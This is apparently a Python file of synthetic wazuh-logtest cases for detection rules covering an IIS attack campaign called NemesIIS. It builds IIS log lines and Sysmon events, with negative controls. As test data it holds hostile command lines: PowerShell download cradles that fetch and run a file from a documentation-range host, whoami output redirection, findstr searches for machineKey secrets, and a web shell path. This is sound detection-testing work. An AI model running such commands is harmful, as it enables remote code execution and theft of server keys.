"""Synthetic NemesIIS test cases for wazuh-logtest.

Each case is (name, [events], expected). Events in one case are replayed in a
single logtest session, so correlation rules can see the earlier events.
`expected` is (rule_id, level) for the last event, or None when no NemesIIS
rule may fire on it (a negative control).

All addresses are documentation ranges (RFC 5737). Request paths carry the
published indicator shapes only. They are not working exploit payloads.
"""

import json

SRV = "10.0.0.5"
ATTACKER = "203.0.113.7"
OTHER = "198.51.100.23"


def iis(stem, query="-", status=200, src=ATTACKER, method="GET", ua="-"):
    """One IIS W3C line in the default field order."""
    return (f"2026-12-09 14:02:11 {SRV} {method} {stem} {query} 443 - {src} "
            f"{ua} - {status} 0 0 15")


def sysmon(event_id, **eventdata):
    """One Sysmon event as the Windows agent forwards it from EventChannel.

    The live EventChannel decoder keeps JSON escaping, so a path value reads
    C:\\\\Windows\\\\Temp in the decoded field. Doubling the backslashes here
    makes the JSON decoder used in test mode produce the same value.
    """
    eventdata = {k: v.replace("\\", "\\\\") for k, v in eventdata.items()}
    return json.dumps({"win": {
        "system": {
            "providerName": "Microsoft-Windows-Sysmon",
            "eventID": str(event_id),
            "channel": "Microsoft-Windows-Sysmon/Operational",
            "computer": "IIS-LAB01",
            "severityValue": "INFORMATION",
        },
        "eventdata": eventdata,
    }})


def proc(image, command_line, parent=r"c:\windows\system32\inetsrv\w3wp.exe"):
    return sysmon(1, image=image, commandLine=command_line, parentImage=parent,
                  user=r"IIS APPPOOL\DefaultAppPool")


def filecreate(image, target):
    return sysmon(11, image=image, targetFilename=target)


CMD = r"C:\Windows\System32\cmd.exe"
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
WINSXS = ("/.../.../.../.../.../.../.../Windows/WinSxS/"
          "amd64_microsoft-windows-aspnet_webadmin_b03f5f7f11d50a3a_10.0.20348.1_none/default.aspx")

CASES = [
    # --- Layer 1: IIS access log -------------------------------------------
    ("IIS: WinSxS aspnet_webadmin traversal", [iis(WINSXS, status=404)], (114271, 12)),
    ("IIS: WinSxS traversal answered 200", [iis(WINSXS, status=200)], (114271, 12)),
    ("IIS: .NET code fragments in path",
     [iis("/(X(A))/x/Shared+Sub+New()+HttpContext.Current.Response/default.aspx", status=400)],
     (114272, 12)),
    ("IIS: cookieless token with raw typographic quote",
     [iis("/(X(A))/:\u201d,1)/page.aspx", status=400)], (114273, 10)),
    ("IIS: cookieless token with percent-encoded line separator",
     [iis("/(S(k2v))/a%E2%80%A8b/page.aspx", status=400)], (114273, 10)),
    ("IIS: scanner probe", [iis("/nemesiis-probe.aspx", status=404)], (114274, 10)),
    ("IIS: output read-back alone", [iis("/o_k3j9x2.txt")], (114276, 8)),
    ("IIS negative: normal page", [iis("/default.aspx")], None),
    ("IIS negative: legitimate cookieless session",
     [iis("/(S(lit3py55t21z5v55vlm25s55))/orders.aspx", "id=42")], None),
    ("IIS negative: login redirect with query",
     [iis("/Account/Login.aspx", "ReturnUrl=%2fadmin", status=302)], None),
    ("IIS negative: ordinary text file", [iis("/files/report_2026.txt")], None),

    # --- Layer 2: Sysmon Event 1, process creation ------------------------
    ("Sysmon 1: w3wp -> cmd with NEMESIIS marker",
     [proc(CMD, r'cmd /c echo NEMESIIS-RCE:7f3a & whoami')], (114281, 15)),
    ("Sysmon 1: w3wp -> cmd redirecting to o_xxxxxx.txt",
     [proc(CMD, r'"C:\Windows\System32\cmd.exe" /c whoami > C:\Windows\TEMP\o_k3j9x2.txt 2>&1')],
     (114281, 15)),
    ("Sysmon 1: w3wp -> whoami.exe directly",
     [proc(r"C:\Windows\System32\whoami.exe", "whoami")], (114280, 12)),
    ("Sysmon 1: w3wp -> powershell download cradle",
     [proc(PS, r"powershell -c $b='C:\ProgramData\b.bat'; (New-Object System.Net.WebClient)"
               r".DownloadFile('http://198.51.100.23:4999/s',$b); & $b")],
     (114286, 14)),
    ("Sysmon 1: w3wp -> findstr machineKey",
     [proc(r"C:\Windows\System32\findstr.exe",
           r'findstr /s /i /c:"machineKey" "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\*.config"')],
     (114284, 13)),
    ("Sysmon 1: admin shell -> findstr machineKey",
     [proc(r"C:\Windows\System32\findstr.exe", r'findstr /i validationKey C:\inetpub\wwwroot\web.config',
           parent=CMD)],
     (114285, 10)),
    ("Sysmon 1: w3wp -> vbc.exe compile",
     [proc(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe",
           r'"vbc.exe" /noconfig @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1\2\x.cmdline"')],
     (114282, 7)),
    ("Sysmon 1 negative: w3wp -> csc.exe normal C# compile",
     [proc(r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe",
           r'"csc.exe" /noconfig @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1\2\y.cmdline"')],
     None),
    ("Sysmon 1 negative: admin runs whoami from explorer",
     [proc(r"C:\Windows\System32\whoami.exe", "whoami", parent=r"C:\Windows\explorer.exe")], None),
    ("Sysmon 1 negative: crypto MachineKeys folder lookup",
     [proc(r"C:\Windows\System32\findstr.exe",
           r'findstr /s /i machinekeys C:\ProgramData\Microsoft\Crypto\RSA\MachineKeys\*', parent=CMD)],
     None),

    # --- Layer 3: Sysmon Event 11, file creation --------------------------
    ("Sysmon 11: keyed _vti_ web shell",
     [filecreate(r"c:\windows\system32\inetsrv\w3wp.exe",
                 r"C:\inetpub\wwwroot\aspnet_client\_vti_4f2a9c.aspx")], (114291, 14)),
    ("Sysmon 11: w3wp writes .aspx under inetpub",
     [filecreate(r"c:\windows\system32\inetsrv\w3wp.exe", r"C:\inetpub\wwwroot\upload\shell.aspx")],
     (114290, 12)),
    ("Sysmon 11: cmd writes o_xxxxxx.txt output file",
     [filecreate(CMD, r"C:\Windows\Temp\o_k3j9x2.txt")], (114292, 11)),
    ("Sysmon 11 negative: ASP.NET compiled assembly",
     [filecreate(r"c:\windows\system32\inetsrv\w3wp.exe",
                 r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\1\2\App_Web_x1y2.dll")],
     None),
    ("Sysmon 11 negative: Web Deploy publishes a page",
     [filecreate(r"C:\Program Files\IIS\Microsoft Web Deploy V3\msdeploy.exe",
                 r"C:\inetpub\wwwroot\default.aspx")],
     None),

    # --- Layer 4: correlation ----------------------------------------------
    ("Correlation: exploit request then read-back, same source",
     [iis(WINSXS, status=404), iis("/o_k3j9x2.txt")], (114277, 14)),
    ("Correlation negative: read-back from a different source",
     [iis(WINSXS, status=404), iis("/o_k3j9x2.txt", src=OTHER)], (114276, 8)),
    ("Correlation: exploit request then w3wp spawns whoami",
     [iis(WINSXS, status=404), proc(r"C:\Windows\System32\whoami.exe", "whoami")], (114295, 15)),
    ("Correlation: w3wp spawns whoami, then the exploit request arrives",
     [proc(r"C:\Windows\System32\whoami.exe", "whoami"), iis(WINSXS, status=404)], (114296, 15)),
    # Wazuh does not reuse an event that already fired a correlation of equal or
    # higher level: the request fired 114296 (15), so the read-back stays 114276.
    ("Correlation: no double escalation after 114296 (process, request, read-back)",
     [proc(r"C:\Windows\System32\whoami.exe", "whoami"), iis(WINSXS, status=404),
      iis("/o_k3j9x2.txt")], (114276, 8)),
    ("Correlation: exploit request then w3wp download cradle",
     [iis(WINSXS, status=404),
      proc(PS, r"powershell -c (New-Object Net.WebClient).DownloadFile('http://198.51.100.23/x','C:\ProgramData\x.exe')")],
     (114295, 15)),
]
